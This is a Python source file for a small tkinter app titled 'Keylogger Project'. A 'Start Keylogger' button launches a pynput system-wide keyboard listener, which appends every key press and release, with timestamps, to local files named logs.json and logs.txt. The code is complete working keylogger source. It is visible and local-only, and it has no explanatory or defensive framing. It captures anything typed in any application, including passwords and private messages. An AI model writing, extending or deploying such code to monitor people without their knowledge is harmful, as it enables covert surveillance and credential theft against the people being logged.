import tkinter as tk
from pynput import keyboard
import json
import threading
from datetime import datetime

# ---------------- GUI SETUP ----------------
root = tk.Tk()
root.geometry("350x350")
root.title("Keylogger Project")
root.configure(bg="lavender")

# ---------------- DATA ----------------
key_list = []
key_strokes = ""
listener = None

# ---------------- FILE HANDLERS ----------------
def update_txt_file(text):
    with open("logs.txt", "a", encoding="utf-8") as f:
        f.write(text)

def update_json_file():
    with open("logs.json", "w", encoding="utf-8") as f:
        json.dump(key_list, f, indent=2)

# ---------------- KEY EVENTS ----------------
def on_press(key):
    entry = {
        "event": "press",
        "key": str(key),
        "time": datetime.now().isoformat()
    }
    key_list.append(entry)
    update_json_file()

def on_release(key):
    global key_strokes

    entry = {
        "event": "release",
        "key": str(key),
        "time": datetime.now().isoformat()
    }
    key_list.append(entry)
    update_json_file()

    key_strokes += str(key) + " "
    update_txt_file(str(key) + " ")

# ---------------- START KEYLOGGER ----------------
def start_keylogger():
    global listener

    if listener is not None:
        return  # already running

    print("[+] Keylogger running")
    listener = keyboard.Listener(
        on_press=on_press,
        on_release=on_release
    )
    listener.start()

# ---------------- UI ----------------
tk.Label(root, text="Keylogger", font=("Verdana", 12, "bold"), bg="lavender").pack(pady=20)
tk.Button(root, text="Start Keylogger", command=lambda: threading.Thread(target=start_keylogger).start()).pack()

root.mainloop()
